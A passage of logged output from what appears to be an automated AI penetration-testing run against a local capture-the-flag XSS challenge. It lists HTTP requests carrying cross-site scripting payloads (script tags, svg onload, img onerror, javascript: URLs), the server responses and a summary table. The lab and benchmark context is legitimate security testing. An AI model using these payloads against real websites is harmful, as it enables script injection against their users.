<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;a href=javascript:alert('XSS')&gt;x&lt;/a&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>


Regexp Match: not found

--- Request #8 ---
URL: http://127.0.0.1:33082/page?name=eyJmbGFnIjoiWFNTIn0=
Path: /page?name=eyJmbGFnIjoiWFNTIn0=
HTTPS: false
Status: 200
Size: 931 bytes
Duration: 217ms
request #8 packet (preview):
GET /page?name=eyJmbGFnIjoiWFNTIn0= HTTP/1.1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-1959651719.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 03:43:26 GMT
Content-Length: 931


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    eyJmbGFnIjoiWFNTIn0=
                </form>
            </div>
        </div>
    </html>

Regexp Match [solution-text.{0,140}]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                        ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 |                     eyJmbGFnIjoiWFNTIn0=
  25 |                 </form>


--- Request #9 ---
URL: http://127.0.0.1:33082/page?name=flag
Path: /page?name=flag
HTTPS: false
Status: 200
Size: 915 bytes
Duration: 201ms
request #9 packet (preview):
GET /page?name=flag HTTP/1.1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-211036544.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 03:43:26 GMT
Content-Length: 915


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    flag
                </form>
            </div>
        </div>
    </html>

Regexp Match [solution-text.{0,140}]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                        ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 |                     flag
  25 |                 </form>


--- Request #10 ---
URL: http://127.0.0.1:33082/page?name=
Path: /page?name=
HTTPS: false
Status: 200
Size: 921 bytes
Duration: 211ms
request #10 packet (preview):
GET /page?name= HTTP/1.1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-2302467340.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 03:43:26 GMT
Content-Length: 921


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_circle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

Regexp Match [solution-text.{0,140}]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/new_circle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                                        ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 |                     
  25 |                 </form>


--- Request #11 ---
URL: http://127.0.0.1:33082/page?name=alert('XSS')
Path: /page?name=alert('XSS')
HTTPS: false
Status: 200
Size: 923 bytes
Duration: 216ms
request #11 packet (preview):
GET /page?name=alert('XSS') HTTP/1.1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-1731058430.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 03:43:26 GMT
Content-Length: 923


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    alert('XSS')
                </form>
            </div>
        </div>
    </html>

Regexp Match [solution-text.{0,140}]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                        ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 |                     alert('XSS')
  25 |                 </form>


--- Request #12 ---
URL: http://127.0.0.1:33082/page?name='>
Path: /page?name='>
HTTPS: false
Status: 200
Size: 913 bytes
Duration: 207ms
request #12 packet (preview):
GET /page?name='> HTTP/1.1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-3718424938.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 03:43:26 GMT
Content-Length: 913


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    '>
                </form>
            </div>
        </div>
    </html>

Regexp Match [solution-text.{0,140}]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                        ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 |                     '>
  25 |                 </form>


--- Request #13 ---
URL: http://127.0.0.1:33082/page?name="><img src=x onerror=alert('XSS')>
Path: /page?name="><img src=x onerror=alert('XSS')>
HTTPS: false
Status: 0
Size: 0 bytes
Duration: 9ms
request #13 packet (preview):
GET /page?name="><img src=x onerror=alert('XSS')> HTTP/1.1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-4119146742.txt
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name="&gt;&lt;img src=x onerror=alert(\'XSS\')&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>


Regexp Match: not found

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page?name=<script>alert('XSS')</script> | 200 | 921 | 206ms | 
2 | /page?name=<svg/onload=alert('XSS')> | 200 | 936 | 214ms | 
3 | /page?name=<iframe src=javascript:alert('XSS')> | 0 | 0 | 6ms | 
4 | /page?name=<body onload=alert('XSS')> | 0 | 0 | 7ms | 
5 | /page?name=<img src=1 onerror=alert('XSS')> | 0 | 0 | 9ms | 
6 | /page?name=javascript:alert('XSS') | 200 | 934 | 198ms | 
7 | /page?name=<a href=javascript:alert('XSS')>x</a> | 0 | 0 | 4ms | 
8 | /page?name=eyJmbGFnIjoiWFNTIn0= | 200 | 931 | 217ms | 
9 | /page?name=flag | 200 | 915 | 201ms | 
10 | /page?name= | 200 | 921 | 211ms | 
11 | /page?name=alert('XSS') | 200 | 923 | 216ms | 
12 | /page?name='> | 200 | 913 | 207ms | 
13 | /page?name="><img src=x onerror=alert('XSS')> | 0 | 0 | 9ms | 

[info] multi-packet summary: requests=13, sent=13, responses=13, filtered=0, errors=0, status=map[0:5 200:8]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/9_do_http_request_probe_success_vectors/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/9_do_http_request_probe_success_vectors/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/9_do_http_request_probe_success_vectors/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/9_do_http_request_probe_success_vectors/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/9_do_http_request_probe_success_vectors/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/9_do_http_request_probe_success_vectors/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/9_do_http_request_probe_success_vectors/manifest.json)
